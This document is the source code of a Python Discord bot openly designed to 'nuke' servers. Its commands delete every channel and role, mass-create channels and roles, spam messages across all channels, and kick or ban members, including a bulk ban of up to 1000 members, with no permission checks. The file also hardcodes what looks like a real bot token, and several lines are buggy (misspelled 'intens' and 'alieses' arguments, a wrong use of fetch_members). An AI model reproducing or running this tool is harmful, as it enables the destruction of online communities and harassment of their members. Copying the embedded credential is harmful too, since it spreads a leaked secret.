import discord as d
from discord import guild
from discord.ext import commands
from discord.ext.commands import bot
import os
import random

intents = d.Intents.all()

intents.members = True
TOKEN = 'ODY2OTczMDc4MDcxMDE3NDky.YPaVmQ.2658lDBo7IUZFskTwjB6iEzXnBQ'
client = commands.Bot(command_prefix='.',intens=intents)


@client.event
async def on_ready():
    game = d.Game('NUKE THE SERVER')
    print('Ready to nuke')
    await client.change_presence(status=d.Status.dnd, activity=game)


def delete_all_channels():
    @client.command()
    async def nuke(ctx):
        await ctx.channel.purge(limit=1)
        for channel in list(client.get_all_channels()):
            await channel.delete()
        new_channel = 'server nuked'
        await ctx.guild.create_text_channel(name=new_channel)
        print('Server nuked')


def spam_new_channels():
    @client.command()
    async def create(ctx, channelName, amount=1):
        await ctx.channel.purge(limit=1)
        for new_channel in range(0, int(amount)):
            await ctx.guild.create_text_channel(name=channelName)
            print(f'{channelName} was created')

    @create.error
    async def create_error(ctx, error):
        if isinstance(error, d.ext.commands.MissingRequiredArgument):
            await ctx.send('Pls mention all of the required arguments')


def spam_messages():
    @client.command()
    async def spam(ctx, message, amount=1):
        counter = 0
        await ctx.channel.purge(limit=1)
        while counter < amount:
            for channel in list(client.get_all_channels()):
                await channel.send(message)
                print(f'Sent {message} at the channel: {channel}')
            counter += 1

    @spam.error
    async def spam_error(ctx, error):
        if isinstance(error, d.ext.commands.MissingRequiredArgument):
            await ctx.send('Pls insert the message you want to spam')


def delete_all_roles():
    @client.command(alieses=['dRoles'])
    async def droles(ctx):
        for role in list(ctx.guild.roles):
            try:
                await role.delete()
                print(f'{role} has been deleted')
            except:
                continue


def create_roles():
    @client.command(alieses=["cRoles"])
    async def croles(ctx, new_role_name, amount):
        for reps in range(1, int(amount) + 1):
            await ctx.guild.create_role(name=new_role_name)
            print(f'{new_role_name} has been created')

    @croles.error
    async def croles_error(ctx, error):
        if isinstance(error, d.ext.commands.MissingRequiredArgument):
            await ctx.send("Pls specify the name of the new role and the amount of the roles")


def kick_user():
    @client.command(aliases=['Kick', 'KICK', 'kic', 'Kic', ' kick', ' KICK', ' kic', ' Kic'])
    async def kick(ctx, member: d.Member, *, reason=None):
        kick_mbed = d.Embed(
            title='Success',
            description=f'{member} was kicked from the server')
        await member.kick(reason=reason)
        await ctx.send(embed=kick_mbed)

    @kick.error
    async def kick_error(ctx, error):
        if isinstance(error, d.ext.commands.MissingRequiredArgument):
            await ctx.send('Please mention a valid user')


def ban_user():
    @client.command(aliases=['Ban', 'BAN', ' Ban', ' ban', ' BAN'])
    async def ban(ctx, member: d.Member, *, reason=None):
        ban_mbed = d.Embed(
            title='Success',
            description=f'{member} was banned from the server')
        await member.ban(reason=reason)
        await ctx.send(embed=ban_mbed)

    @ban.error
    async def ban_error(ctx, error):
        if isinstance(error, d.ext.commands.MissingRequiredArgument):
            await ctx.send('Please mention a valid user')


def ban_all():
    @client.command()
    async def bans(ctx):
        for member in list(ctx.guild.fetch_members(limit=1000)):
            await member.ban()



spam_new_channels()
delete_all_channels()
spam_messages()
delete_all_roles()
create_roles()
kick_user()
ban_user()
ban_all()
client.run(TOKEN)
